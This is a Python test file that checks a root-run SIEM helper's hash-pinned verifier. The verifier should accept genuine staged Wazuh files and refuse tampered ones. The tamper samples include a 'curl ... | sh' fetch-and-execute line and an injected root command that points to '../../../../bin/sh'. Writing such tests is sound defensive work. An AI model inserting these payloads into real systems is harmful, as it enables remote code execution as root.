"""The root helper's pinned configuration (Environment 2: Ubuntu SIEM).
Run from backend/: python test_siem_helper.py. Runs the verifier embedded in
siem/wazuh/smartyara-siem (the exact code install-config runs as root) on
genuine staged files built by siem/wazuh/apply.py and on tampered ones. No
SSH, no VM."""
import importlib.util, os, re, subprocess, sys, tempfile

BACKEND = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(BACKEND)
HELPER = os.path.join(ROOT, "siem", "wazuh", "smartyara-siem")
TMP = tempfile.mkdtemp()

spec = importlib.util.spec_from_file_location("apply", os.path.join(ROOT, "siem", "wazuh", "apply.py"))
apply = importlib.util.module_from_spec(spec)
spec.loader.exec_module(apply)

HELPER_TEXT = open(HELPER, encoding="utf-8").read().replace("\r\n", "\n")
PINS = dict(re.findall(r'^(PIN_[A-Z_]+)="([^"]*)"$', HELPER_TEXT, re.M))
VERIFIER = os.path.join(TMP, "verifier.py")
with open(VERIFIER, "w", encoding="utf-8") as f:
    f.write(re.search(r"# BEGIN VERIFIER\n(.*?)# END VERIFIER", HELPER_TEXT, re.S).group(1))

ORIG_CONF = """<ossec_config>
  <global>
    <jsonout_output>yes</jsonout_output>
  </global>

  <syscheck>
    <disabled>no</disabled>
    <frequency>43200</frequency>
    <directories>/etc,/usr/bin,/usr/sbin</directories>
  </syscheck>

  <localfile>
    <log_format>syslog</log_format>
    <location>/var/ossec/logs/active-responses.log</location>
  </localfile>
</ossec_config>
"""
ORIG_CONF_NO_AR_LOG = ORIG_CONF.replace(
    "    <location>/var/ossec/logs/active-responses.log</location>",
    "    <location>/var/log/syslog</location>")
ORIG_DEC = ('<!-- Local Decoders -->\n<decoder name="local_decoder_example">\n'
            '  <program_name>local_decoder_example</program_name>\n</decoder>\n')
ORIG_RUL = ('<!-- Local rules -->\n<group name="local,syslog,sshd,">\n'
            '  <rule id="100001" level="5">\n    <if_sid>5716</if_sid>\n'
            '    <srcip>1.1.1.1</srcip>\n    <description>sshd: example</description>\n'
            '  </rule>\n</group>\n')

def write(name, text):
    path = os.path.join(TMP, name)
    with open(path, "w", encoding="utf-8", newline="\n") as f:
        f.write(text)
    return path

def accepted(kind, staged_text, original_text, pins) -> bool:
    staged = write("staged", staged_text)
    original = write("original", original_text) if original_text is not None else "-"
    return subprocess.run([sys.executable, "-I", VERIFIER, kind, staged, original, pins],
                          capture_output=True).returncode == 0

def genuine():
    return {"yara.sh": apply.read_local("yara.sh"),
            "decoder": apply.merged(ORIG_DEC, apply.read_local("local_decoder.xml")),
            "rules": apply.merged(ORIG_RUL, apply.read_local("local_rules.xml")),
            "ossec": apply.new_ossec_conf(ORIG_CONF),
            "ossec_no_ar_log": apply.new_ossec_conf(ORIG_CONF_NO_AR_LOG)}

# ── the helper carries this release's hashes ────────────────────────────────
def test_helper_pins_match_this_release():
    assert PINS == apply.pinned_hashes(), "run: python siem/wazuh/apply.py --pin-helper"
    assert all(PINS.values())

def test_checks_run_before_anything_changes():
    section = re.search(r"\ninstall-config\)\n(.*?)\n    ;;", HELPER_TEXT, re.S).group(1)
    first_write = min(section.index(w) for w in ("backup_originals", "install -o", "replace_keep"))
    checks = [m.start() for m in re.finditer(r"verify_staged ", section)]
    assert len(checks) == 4 and max(checks) < first_write
    assert section.index("cp --no-dereference") < min(checks)       # checks run on root's copies
    assert 'die "this helper has no pinned hashes' in section

# ── genuine files are accepted ───────────────────────────────────────────────
def test_genuine_files_are_accepted():
    g = genuine()
    assert accepted("file", g["yara.sh"], None, PINS["PIN_YARA_SH"])
    assert accepted("blocks", g["decoder"], ORIG_DEC, PINS["PIN_DECODER"])
    assert accepted("blocks", g["rules"], ORIG_RUL, PINS["PIN_RULES"])
    assert accepted("blocks", g["ossec"], ORIG_CONF, PINS["PIN_OSSEC"])
    assert accepted("blocks", g["ossec_no_ar_log"], ORIG_CONF_NO_AR_LOG, PINS["PIN_OSSEC"])

def test_reinstall_over_an_installed_config_is_accepted():
    # the live file already has the blocks (no backup yet): they are ignored
    g = genuine()
    assert accepted("blocks", apply.new_ossec_conf(g["ossec"]), g["ossec"], PINS["PIN_OSSEC"])
    assert accepted("blocks", apply.merged(g["decoder"], apply.read_local("local_decoder.xml")),
                    g["decoder"], PINS["PIN_DECODER"])

# ── tampered files are refused ───────────────────────────────────────────────
def test_tampered_yara_sh_is_refused():
    y = genuine()["yara.sh"]
    assert not accepted("file", y + "\ncurl -s http://203.0.113.5/x | sh\n", None, PINS["PIN_YARA_SH"])
    assert not accepted("file", y.replace("yara", "YARA", 1), None, PINS["PIN_YARA_SH"])
    assert not accepted("file", y, None, "")                               # no pins: refused

def test_tampered_decoder_is_refused():
    d = genuine()["decoder"]
    pins = PINS["PIN_DECODER"]
    assert not accepted("blocks", d.replace("yara_sha256", "yara_sha256x"), ORIG_DEC, pins)
    assert not accepted("blocks", d + '<decoder name="evil"><prematch>x</prematch></decoder>\n',
                        ORIG_DEC, pins)                                     # outside the block
    assert not accepted("blocks", d.replace("local_decoder_example", "other", 1), ORIG_DEC, pins)
    assert not accepted("blocks", d + apply.read_local("local_decoder.xml"), ORIG_DEC, pins)

def test_tampered_rules_are_refused():
    r = genuine()["rules"]
    pins = PINS["PIN_RULES"]
    assert not accepted("blocks", r.replace('level="12"', 'level="15"', 1), ORIG_RUL, pins)
    extra = ('<group name="evil,"><rule id="100999" level="3"><match>x</match>'
             '<description>x</description></rule></group>\n')
    assert not accepted("blocks", r + extra, ORIG_RUL, pins)
    assert not accepted("blocks", ORIG_RUL, ORIG_RUL, pins)                 # block missing

def test_tampered_ossec_conf_is_refused():
    o = genuine()["ossec"]
    pins = PINS["PIN_OSSEC"]
    # a root command outside the SmartYARA blocks
    evil = ("  <command>\n    <name>evil</name>\n    <executable>../../../../bin/sh</executable>\n"
            "  </command>\n")
    assert not accepted("blocks", o.replace("</ossec_config>", evil + "</ossec_config>"),
                        ORIG_CONF, pins)
    # the active-response block changed (another script, or more rules)
    assert not accepted("blocks", o.replace("<executable>yara.sh</executable>",
                                            "<executable>evil.sh</executable>"), ORIG_CONF, pins)
    assert not accepted("blocks", o.replace("100300,100301", "100300,100301,550"), ORIG_CONF, pins)
    assert not accepted("blocks", o.replace("<executable>yara.bat</executable>",
                                            "<executable>evil.bat</executable>"), ORIG_CONF, pins)
    assert not accepted("blocks", o.replace("100303,100304", "100303,100304,554"), ORIG_CONF, pins)
    # a block missing, duplicated, or the blocks in the wrong order
    blocks = apply._BLOCK_RE.findall(o)
    assert not accepted("blocks", o.replace(blocks[0], "", 1), ORIG_CONF, pins)
    assert not accepted("blocks", o.replace(blocks[1], blocks[1] * 2, 1), ORIG_CONF, pins)
    swapped = o.replace(blocks[0], "@@A@@", 1).replace(blocks[1], blocks[0], 1).replace("@@A@@", blocks[1])
    assert not accepted("blocks", swapped, ORIG_CONF, pins)
    # the rest of the file is not the original
    assert not accepted("blocks", o.replace("<frequency>43200", "<frequency>60"), ORIG_CONF, pins)

if __name__ == "__main__":
    tests = [(n, f) for n, f in list(globals().items()) if n.startswith("test_") and callable(f)]
    failed = 0
    for name, fn in tests:
        try:
            fn()
            print(f"PASS {name}")
        except Exception as e:
            failed += 1
            import traceback
            traceback.print_exc()
            print(f"FAIL {name}: {e}")
    print(f"\n{len(tests) - failed}/{len(tests)} passed")
    sys.exit(1 if failed else 0)
